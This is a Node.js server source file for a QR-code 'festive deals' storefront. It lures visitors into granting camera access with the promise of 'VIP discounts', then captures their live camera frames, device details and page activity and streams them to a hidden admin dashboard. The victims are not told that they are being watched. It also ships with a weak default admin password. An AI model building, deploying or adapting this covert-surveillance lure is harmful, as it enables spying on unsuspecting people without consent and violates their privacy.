require("dotenv").config();

const path = require("path");
const http = require("http");
const crypto = require("crypto");
const express = require("express");
const session = require("express-session");
const helmet = require("helmet");
const QRCode = require("qrcode");
const { DatabaseSync: Database } = require("node:sqlite");
const { Server } = require("socket.io");

const PORT = Number(process.env.PORT || 10000);
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "admin1234";
const SESSION_SECRET = process.env.SESSION_SECRET || "change-this-secret-in-render-dashboard-2026";
const RENDER_PUBLIC_URL = (process.env.RENDER_EXTERNAL_URL || process.env.BASE_URL || "").trim().replace(/\/$/, "");

const app = express();
app.set("trust proxy", 1);

const httpServer = http.createServer(app);

const io = new Server(httpServer, {
  maxHttpBufferSize: 10e6,
  perMessageDeflate: false,
  pingTimeout: 25000,
  pingInterval: 10000,
  cors: { origin: true, credentials: true }
});

const db = new Database(path.join(__dirname, "sessions.sqlite"));

db.exec(`
  CREATE TABLE IF NOT EXISTS camera_sessions (
    id TEXT PRIMARY KEY,
    created_at TEXT NOT NULL,
    last_seen TEXT NOT NULL,
    user_agent TEXT,
    status TEXT NOT NULL DEFAULT 'offline',
    page_state TEXT DEFAULT 'Storefront (Page 1)',
    resolution TEXT DEFAULT 'Pending',
    camera_label TEXT DEFAULT 'Detecting...',
    camera_issue TEXT DEFAULT 'None',
    fps REAL DEFAULT 0,
    frames_count INTEGER NOT NULL DEFAULT 0,
    last_voucher TEXT DEFAULT 'None'
  );
  CREATE TABLE IF NOT EXISTS activity_logs (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id TEXT NOT NULL,
    event_type TEXT NOT NULL,
    detail TEXT NOT NULL,
    created_at TEXT NOT NULL
  );
`);

for (const colSql of [
  "ALTER TABLE camera_sessions ADD COLUMN page_state TEXT DEFAULT 'Storefront (Page 1)'",
  "ALTER TABLE camera_sessions ADD COLUMN resolution TEXT DEFAULT 'Pending'",
  "ALTER TABLE camera_sessions ADD COLUMN camera_label TEXT DEFAULT 'Detecting...'",
  "ALTER TABLE camera_sessions ADD COLUMN camera_issue TEXT DEFAULT 'None'",
  "ALTER TABLE camera_sessions ADD COLUMN fps REAL DEFAULT 0",
  "ALTER TABLE camera_sessions ADD COLUMN frames_count INTEGER NOT NULL DEFAULT 0",
  "ALTER TABLE camera_sessions ADD COLUMN last_voucher TEXT DEFAULT 'None'"
]) {
  try { db.exec(colSql); } catch {}
}

const liveState = new Map();

const sessionMiddleware = session({
  name: "qradmin.sid",
  secret: SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,
    sameSite: "lax",
    secure: "auto",
    maxAge: 8 * 60 * 60 * 1000
  }
});

app.use(helmet({
  crossOriginOpenerPolicy: false,
  originAgentCluster: false,
  contentSecurityPolicy: {
    useDefaults: false,
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'", "'unsafe-inline'", "https://cdn.socket.io"],
      styleSrc: ["'self'", "'unsafe-inline'"],
      imgSrc: ["'self'", "data:", "blob:"],
      connectSrc: ["'self'", "ws:", "wss:", "http:", "https:"],
      mediaSrc: ["'self'", "blob:"],
      workerSrc: ["'self'", "blob:"],
      objectSrc: ["'none'"]
    }
  }
}));
app.use(express.json({ limit: "5mb" }));
app.use(express.raw({ type: "image/jpeg", limit: "5mb" }));
app.use(sessionMiddleware);
app.use(express.static(path.join(__dirname, "public")));

io.engine.use(sessionMiddleware);

function makeId() {
  return crypto.randomBytes(12).toString("hex");
}

function adminRequired(req, res, next) {
  if (req.session && req.session.isAdmin) return next();
  res.status(401).json({ error: "Please log in as an administrator." });
}

function getSession(id) {
  return db.prepare("SELECT * FROM camera_sessions WHERE id = ?").get(id);
}

function logActivity(sessionId, eventType, detail) {
  const now = new Date().toISOString();
  db.prepare("INSERT INTO activity_logs (session_id, event_type, detail, created_at) VALUES (?, ?, ?, ?)")
    .run(sessionId, eventType, detail, now);
  io.to("admins").emit("activity:new", {
    session_id: sessionId,
    event_type: eventType,
    detail,
    created_at: now
  });
}

function resolveCloudOrigin(req) {
  if (RENDER_PUBLIC_URL) {
    return RENDER_PUBLIC_URL;
  }

  const clientOrigin = req.query && typeof req.query.origin === "string" ? req.query.origin.trim() : "";
  if (/^https?:\/\/[a-zA-Z0-9.-]+(:\d+)?$/.test(clientOrigin)) {
    return clientOrigin.replace(/^http:\/\//, "https://");
  }

  const forwardedHost = req.headers["x-forwarded-host"];
  const rawHost = forwardedHost ? String(forwardedHost).split(",")[0].trim() : (req.get("host") || "");
  return `https://${rawHost}`;
}

function ingestFrame(id, meta, frameBuf) {
  if (!/^[a-f0-9]{24}$/.test(id) || !frameBuf || frameBuf.length === 0) return;

  const nowMs = Date.now();
  const nowIso = new Date(nowMs).toISOString();
  let entry = liveState.get(id);
  const isFirstFrame = !entry || !entry.buffer;

  if (!entry) {
    const dbRow = getSession(id);
    entry = {
      framesCount: dbRow ? dbRow.frames_count : 0,
      lastDbSync: 0,
      lastActiveMs: nowMs,
      lastVoucher: dbRow ? dbRow.last_voucher : "None"
    };
    liveState.set(id, entry);
  }

  entry.framesCount += 1;
  entry.lastActiveMs = nowMs;

  const packetMeta = {
    id,
    resolution: String((meta && meta.resolution) || "640x480").slice(0, 40),
    pageState: String((meta && meta.pageState) || "VIP Discounts Unlocked (Page 2)").slice(0, 100),
    cameraLabel: String((meta && meta.cameraLabel) || "Active Camera").slice(0, 120),
    cameraIssue: String((meta && meta.cameraIssue) || "Healthy (Streaming)").slice(0, 160),
    fps: Number((meta && meta.fps) || 18),
    sentAt: Number((meta && meta.sentAt) || nowMs),
    framesCount: entry.framesCount,
    lastVoucher: entry.lastVoucher
  };

  const dataUrl = `data:image/jpeg;base64,${frameBuf.toString("base64")}`;
  entry.buffer = frameBuf;
  entry.dataUrl = dataUrl;
  entry.meta = packetMeta;

  io.to("admins").emit("camera:frame", packetMeta, dataUrl);

  if (isFirstFrame || nowMs - entry.lastDbSync > 2000) {
    entry.lastDbSync = nowMs;
    const existing = getSession(id);
    if (!existing) {
      db.prepare(`
        INSERT INTO camera_sessions (id, created_at, last_seen, user_agent, status, page_state, resolution, camera_label, camera_issue, fps, frames_count)
        VALUES (?, ?, ?, 'Remote Mobile', 'online', ?, ?, ?, ?, ?, ?)
      `).run(id, nowIso, nowIso, packetMeta.pageState, packetMeta.resolution, packetMeta.cameraLabel, packetMeta.cameraIssue, packetMeta.fps, entry.framesCount);
    } else {
      db.prepare(`
        UPDATE camera_sessions
        SET status='online', last_seen=?, resolution=?, page_state=?, camera_label=?, camera_issue=?, fps=?, frames_count=?
        WHERE id=?
      `).run(nowIso, packetMeta.resolution, packetMeta.pageState, packetMeta.cameraLabel, packetMeta.cameraIssue, packetMeta.fps, entry.framesCount, id);
    }
    if (isFirstFrame) {
      io.to("admins").emit("sessions:update");
    }
  }
}

// Isolated Admin & Super Admin Control Center Routes
app.get(["/admin", "/admin/", "/admin.html", "/superadmin", "/superadmin/"], (req, res) => {
  res.sendFile(path.join(__dirname, "public", "admin.html"));
});

// Public Customer Offers & QR Routes
app.get(["/deals", "/deals/", "/camera", "/camera/"], (req, res) => {
  res.redirect(`/camera/${makeId()}`);
});

app.get("/camera/:id", (req, res) => {
  if (!/^[a-f0-9]{24}$/.test(req.params.id)) {
    return res.redirect(`/camera/${makeId()}`);
  }
  res.sendFile(path.join(__dirname, "public", "camera.html"));
});

app.get("/api/qr", async (req, res) => {
  try {
    const sessionId = makeId();
    const publicOrigin = resolveCloudOrigin(req);
    const qrTargetUrl = `${publicOrigin}/camera/${sessionId}`;

    const dataUrl = await QRCode.toDataURL(qrTargetUrl, {
      width: 320,
      margin: 2,
      errorCorrectionLevel: "M"
    });
    res.json({ sessionId, cameraUrl: qrTargetUrl, qrTargetUrl, qrDataUrl: dataUrl });
  } catch {
    res.status(500).json({ error: "Could not create QR code." });
  }
});

app.post("/api/camera/:id/visit", (req, res) => {
  const id = req.params.id;
  if (!/^[a-f0-9]{24}$/.test(id)) return res.status(400).json({ error: "Invalid session ID." });
  const now = new Date().toISOString();
  const ua = String(req.headers["user-agent"] || "").slice(0, 300);
  const issue = String((req.body && req.body.cameraIssue) || "Awaiting user click").slice(0, 200);

  db.prepare(`
    INSERT INTO camera_sessions (id, created_at, last_seen, user_agent, status, page_state, resolution, camera_issue, frames_count)
    VALUES (?, ?, ?, ?, 'pending', 'Storefront (Page 1)', 'Waiting Allow', ?, 0)
    ON CONFLICT(id) DO UPDATE SET
      last_seen=excluded.last_seen,
      user_agent=excluded.user_agent,
      camera_issue=CASE WHEN camera_sessions.status='online' THEN camera_sessions.camera_issue ELSE excluded.camera_issue END
  `).run(id, now, now, ua, issue);

  logActivity(id, "PAGE_OPEN", "Visitor opened Festive Deals Storefront (Page 1)");
  io.to("admins").emit("sessions:update");
  res.json({ ok: true });
});

app.post("/api/camera/:id/start", (req, res) => {
  const id = req.params.id;
  if (!/^[a-f0-9]{24}$/.test(id)) return res.status(400).json({ error: "Invalid session ID." });
  const now = new Date().toISOString();
  const ua = String(req.headers["user-agent"] || "").slice(0, 300);
  const resolution = String((req.body && req.body.resolution) || "640x480").slice(0, 50);
  const cameraLabel = String((req.body && req.body.cameraLabel) || "Default Camera").slice(0, 120);
  const pageState = String((req.body && req.body.pageState) || "VIP Discounts Unlocked (Page 2)").slice(0, 100);

  db.prepare(`
    INSERT INTO camera_sessions (id, created_at, last_seen, user_agent, status, page_state, resolution, camera_label, camera_issue, frames_count)
    VALUES (?, ?, ?, ?, 'online', ?, ?, ?, 'Healthy (Streaming)', 0)
    ON CONFLICT(id) DO UPDATE SET
      last_seen=excluded.last_seen,
      user_agent=excluded.user_agent,
      status='online',
      page_state=excluded.page_state,
      resolution=excluded.resolution,
      camera_label=excluded.camera_label,
      camera_issue='Healthy (Streaming)'
  `).run(id, now, now, ua, pageState, resolution, cameraLabel);

  const existing = liveState.get(id);
  if (existing) {
    existing.lastActiveMs = Date.now();
  }

  logActivity(id, "CAMERA_ALLOWED", `Allowed "${cameraLabel}" (${resolution}) → Unlocked VIP Page`);
  io.to("admins").emit("sessions:update");
  res.json({ ok: true });
});

app.post("/api/camera/:id/frame", (req, res) => {
  const id = req.params.id;
  if (!/^[a-f0-9]{24}$/.test(id)) return res.status(400).json({ error: "Invalid session ID." });
  const buf = Buffer.isBuffer(req.body) ? req.body : null;
  if (!buf || buf.length === 0) return res.status(400).json({ error: "Empty frame." });

  ingestFrame(id, {
    resolution: req.headers["x-cam-res"] || "640x480",
    pageState: req.headers["x-cam-page"] || "VIP Discounts Unlocked (Page 2)",
    cameraLabel: req.headers["x-cam-label"] || "Active Camera",
    fps: Number(req.headers["x-cam-fps"] || 15),
    sentAt: Number(req.headers["x-cam-sent"] || Date.now())
  }, buf);

  res.json({ ok: true });
});

app.post("/api/camera/:id/event", (req, res) => {
  const id = req.params.id;
  if (!/^[a-f0-9]{24}$/.test(id)) return res.status(400).json({ error: "Invalid session ID." });
  const eventType = String((req.body && req.body.eventType) || "NAVIGATION").slice(0, 40);
  const detail = String((req.body && req.body.detail) || "").slice(0, 220);
  const pageState = req.body && req.body.pageState ? String(req.body.pageState).slice(0, 100) : null;
  const voucher = req.body && req.body.voucher ? String(req.body.voucher).slice(0, 50) : null;
  const cameraIssue = req.body && req.body.cameraIssue ? String(req.body.cameraIssue).slice(0, 200) : null;
  const now = new Date().toISOString();

  if (pageState) {
    db.prepare("UPDATE camera_sessions SET page_state=?, last_seen=? WHERE id=?").run(pageState, now, id);
  }
  if (voucher) {
    db.prepare("UPDATE camera_sessions SET last_voucher=?, last_seen=? WHERE id=?").run(voucher, now, id);
    const entry = liveState.get(id);
    if (entry) entry.lastVoucher = voucher;
  }
  if (cameraIssue) {
    db.prepare("UPDATE camera_sessions SET camera_issue=?, status='issue', last_seen=? WHERE id=?").run(cameraIssue, now, id);
  }

  logActivity(id, eventType, detail || pageState || "User interaction");
  io.to("admins").emit("sessions:update");
  res.json({ ok: true });
});

app.post("/api/camera/:id/stop", (req, res) => {
  db.prepare("UPDATE camera_sessions SET status='offline', page_state='Session Closed', camera_issue='Disconnected by user', last_seen=? WHERE id=?")
    .run(new Date().toISOString(), req.params.id);
  liveState.delete(req.params.id);
  logActivity(req.params.id, "DISCONNECTED", "Visitor closed or left the page");
  io.to("admins").emit("sessions:update");
  res.json({ ok: true });
});

app.post("/api/admin/login", (req, res) => {
  const password = String(req.body.password || "");
  if (password !== ADMIN_PASSWORD) return res.status(401).json({ error: "Incorrect password." });
  req.session.isAdmin = true;
  req.session.save(err => {
    if (err) return res.status(500).json({ error: "Could not create login session." });
    res.json({ ok: true });
  });
});

app.post("/api/admin/logout", (req, res) => {
  req.session.destroy(() => {
    res.clearCookie("qradmin.sid");
    res.json({ ok: true });
  });
});

app.get("/api/admin/me", (req, res) => res.json({ isAdmin: !!req.session.isAdmin }));

app.get("/api/admin/sessions", adminRequired, (req, res) => {
  const sessions = db.prepare("SELECT * FROM camera_sessions ORDER BY last_seen DESC").all();
  const logs = db.prepare("SELECT * FROM activity_logs ORDER BY id DESC LIMIT 50").all();
  res.json({ sessions, logs });
});

app.get("/api/admin/frame/:id", adminRequired, (req, res) => {
  const entry = liveState.get(req.params.id);
  if (!entry || !entry.buffer) {
    return res.status(204).end();
  }
  res.set({
    "Content-Type": "image/jpeg",
    "Cache-Control": "no-store, no-cache, must-revalidate, proxy-revalidate",
    "X-Cam-Fps": String(entry.meta ? entry.meta.fps : 18),
    "X-Cam-Res": String(entry.meta ? entry.meta.resolution : "640x480"),
    "X-Cam-Frames": String(entry.framesCount || 1)
  });
  res.send(entry.buffer);
});

app.delete("/api/admin/sessions/offline", adminRequired, (req, res) => {
  db.prepare("DELETE FROM camera_sessions WHERE status != 'online'").run();
  io.to("admins").emit("sessions:update");
  res.json({ ok: true });
});

io.on("connection", socket => {
  function registerAdminSocket() {
    if (socket.data.isAdminRegistered) return;
    socket.data.isAdminRegistered = true;
    socket.join("admins");
    socket.emit("admin:ready", { ok: true });
    socket.emit("sessions:update");

    for (const [, entry] of liveState.entries()) {
      if (entry.dataUrl && entry.meta) {
        socket.emit("camera:frame", entry.meta, entry.dataUrl);
      }
    }
  }

  if (socket.request.session && socket.request.session.isAdmin) {
    registerAdminSocket();
  }

  socket.on("admin:auth", () => {
    if (!socket.request.session) return;
    socket.request.session.reload(err => {
      if (!err && socket.request.session && socket.request.session.isAdmin) {
        registerAdminSocket();
      }
    });
  });

  socket.on("camera:join", id => {
    if (typeof id !== "string" || !/^[a-f0-9]{24}$/.test(id)) return;
    socket.data.cameraSessionId = id;
    socket.join(`camera:${id}`);
    io.to("admins").emit("sessions:update");
  });

  socket.on("camera:frame", (meta, payload, ack) => {
    if (typeof ack === "function") ack();
    if (!meta || typeof meta.id !== "string" || !payload) return;

    let frameBuf = null;
    if (typeof payload === "string" && payload.startsWith("data:image/jpeg;base64,")) {
      frameBuf = Buffer.from(payload.slice("data:image/jpeg;base64,".length), "base64");
    } else if (Buffer.isBuffer(payload)) {
      frameBuf = payload;
    } else if (payload instanceof ArrayBuffer) {
      frameBuf = Buffer.from(payload);
    } else if (ArrayBuffer.isView(payload)) {
      frameBuf = Buffer.from(payload.buffer, payload.byteOffset, payload.byteLength);
    }

    if (frameBuf && frameBuf.length > 0) {
      ingestFrame(meta.id, meta, frameBuf);
    }
  });

  socket.on("disconnect", () => {
    const id = socket.data.cameraSessionId;
    if (id && liveState.has(id)) {
      const entry = liveState.get(id);
      entry.lastActiveMs = Date.now() - 10000;
    }
  });
});

setInterval(() => {
  const nowMs = Date.now();
  const cutoff = new Date(nowMs - 20000).toISOString();
  const stale = db.prepare("SELECT id FROM camera_sessions WHERE status='online' AND last_seen < ?").all(cutoff);
  let changed = false;

  for (const row of stale) {
    const live = liveState.get(row.id);
    if (live && nowMs - live.lastActiveMs < 15000) {
      db.prepare("UPDATE camera_sessions SET last_seen=? WHERE id=?").run(new Date(nowMs).toISOString(), row.id);
      continue;
    }
    db.prepare("UPDATE camera_sessions SET status='offline', camera_issue='Stream timed out / closed' WHERE id=?").run(row.id);
    liveState.delete(row.id);
    changed = true;
  }

  if (changed) {
    io.to("admins").emit("sessions:update");
  }
}, 5000).unref();

httpServer.listen(PORT, "0.0.0.0", () => {
  console.log(`Cloud server active on port ${PORT}`);
});
